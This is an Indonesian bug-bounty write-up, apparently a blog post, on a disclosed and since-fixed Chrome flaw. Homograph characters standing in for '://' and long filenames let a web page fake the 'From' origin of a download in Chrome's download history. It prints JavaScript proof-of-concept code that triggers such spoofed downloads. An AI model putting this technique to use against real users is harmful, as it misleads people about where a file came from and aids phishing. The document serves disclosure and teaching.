---
title: '[Chromium VRP] Bypass :// Characters on Filename lead to File Origin Spoofing'
date: '2025-06-01T10:18:11.095Z'
slug: chromium-vrp-bypass-characters-on-filename-lead-to-file-origin-spoofing
tags:
  - browsersecurity
  - googlevrp
  - chromiumvrp
  - bugbounty
  - bountytipsbrowser
coverImage: >-
  https://cdn.hashnode.com/res/hashnode/image/upload/v1748774032002/56dda12e-036b-4464-bad7-11ab8ba77925.png
---
Pada kesempatan kali ini saya akan membahas kerentanan yang agak berbeda, yaitu kerentanan browser spoofing. Kerentanan yang saya temukan ini terjadi ketika seorang attacker bisa memanipulasi origin atau source dari suatu file ketika di download. Contoh gampangnya yang seharusnya filenya berasal dari [`https://evil.com`](https://evil.com), attacker bisa memanipulasi file originnya seolah2 itu berasal dari [`https://google.com`](https://google.com).

Yang perlu kita pahami pertama itu, Chrome punya fitur yang dimana kita bisa ngeliat download history beserta filenya, bisa kita liat di `chrome;//downloads` seperti gambar di bawah

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615384560242759/Screenshot_2025-05-21_at_11.48.58.png?ex=683d3256&is=683be0d6&hm=f38c9730106a41247c7dd627ebec2daff6f3a396852def3573232cdebd622240& align="left")

Seketika saya langsung berpikir kalo, "kayaknya bisa deh kalo kita bikin nama file yang panjang sampe membentuk newline yg isinya adalah fake origin".

Oke langsung aja kita test membuat button yang saat kita klik akan langsung download suatu file dengan fake origin. Ketika button tersebut di klik, akan ada script JS yang tereksekusi dan akan download file dengan fake origin. Berikut adalah HTML Code nya

```xml
<script>
  function handleSaveAs() {
    const fileContent = "This is the content of the fake.pdf file.";
    const fileName = "files From https∶//google.com";

    const blob = new Blob([fileContent], { type: "application/pdf" });
    const url = URL.createObjectURL(blob);

    const a = document.createElement("a");
    a.href = url;
    a.download = fileName;

    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);

    URL.revokeObjectURL(url);
    document.getElementById("result").innerText = `File saved as ${fileName}.`;
  }
</script>
```

Ketika di test hasilnya akan langsung blank, karena ternyata Chrome memblokir karakter :// jika ditempatkan dalam filename. Seperti gambar di bawah ini

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615384946376704/image.png?ex=683d3256&is=683be0d6&hm=c03b968b2d83de2dc15f60d0691e165fba2f5fce51a67a763d8a64edfc5d286c&= align="left")

Sekarang kita akan coba membypass nya dengan menggunakan homograph characters, atau bisa juga disebut sebagai karakter yang sekilas sama cuma sebenernya mah beda. Untuk generate homograph characters dari :// saya akan minta tolong ChatGPT

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615385206427679/image.png?ex=683d3256&is=683be0d6&hm=8253770debec7f9275cb31bd30779ee8ec1bf2d67144f7ae4c0603f847d6bc60&= align="left")

Lalu saya akan langsung ganti filename pada script JS dari = ://

ke karakter homograph yang saya dapatkan dari gpt seperti = ︓⁄ ⁄

Dan seperti inilah jadinya

```xml
<script>
  function handleSaveAs() {
    const fileContent = "This is the content of the fake.pdf file.";
    const fileName = "files From https∶⧸⧸google.com";

    const blob = new Blob([fileContent], { type: "application/pdf" });
    const url = URL.createObjectURL(blob);

    const a = document.createElement("a");
    a.href = url;
    a.download = fileName;

    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);

    URL.revokeObjectURL(url);
    document.getElementById("result").innerText = `File saved as ${fileName}.`;
  }
</script>
```

Restriction pada Chrome pun berhasil terbypass!

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615385537515560/image.png?ex=683d3257&is=683be0d7&hm=7ca04ef416c3f2e7c0f24686155dd19e757a1ca6fcaa47a6ca64580505f5e9b5&= align="left")

Sekarang yang perlu kita lakukna hanya tinggal membuat file origin menjadi semakin real, dengan membuat fake origin tersebut terdapat pada line baru. Jadi kita bisa bikin file dengan nama yang panjang sampai file origin tersebut masuk ke dalam line baru pada Chrome download history, sehingga fake origin menjadi terlihat semakin real. Ini adalah contohnya

```xml
<script>
  function handleSaveAs() {
    const fileContent = "This is the content of the fake.pdf file.";
    const fileName = "importantbackupfilecontaininguserdataandsettingsforsystem.apk__________________________________________________________From https∶⧸⧸google.com";

    const blob = new Blob([fileContent], { type: "application/pdf" });
    const url = URL.createObjectURL(blob);

    const a = document.createElement("a");
    a.href = url;
    a.download = fileName;

    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);

    URL.revokeObjectURL(url);
    document.getElementById("result").innerText = `File saved as ${fileName}.`;
  }
</script>
```

Dan file origin menjadi semakin real seperti gambar di bawah ini:

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615385856540753/image.png?ex=683d3257&is=683be0d7&hm=a59c9250346a22326b8bb1bbe5e090703f0cdef0b913d1f50d62321a65b8c30f&= align="left")

Untuk remediasi, Chrome telah menerapkan sistem yang dimana filename yang panjang akan langsung di elide atau dipersingkat, supaya attacker tidak memiliki kesempatan untuk membuat fake origin pada newline untuk meminimalisir spoofing, berikut adalah penampakannya setelah fixed

![](https://cdn.discordapp.com/attachments/1374615384396926976/1374615843836657746/image.png?ex=683d32c4&is=683be144&hm=cdcf931f0403809fe3cc922b14587441e409c9da01a13d7b102f8d8e7903d471&= align="left")

Untuk PoC HTML lengkap dan video PoC nya bisa cek di laporan aslinya yang sudah disclosed ya: [https://issues.chromium.org/u/1/issues/392818696](https://issues.chromium.org/u/1/issues/392818696)

![](https://cdn.hashnode.com/res/hashnode/image/upload/v1748772925834/3fa68c25-a40e-452c-b155-1f37f551b9b6.png align="center")
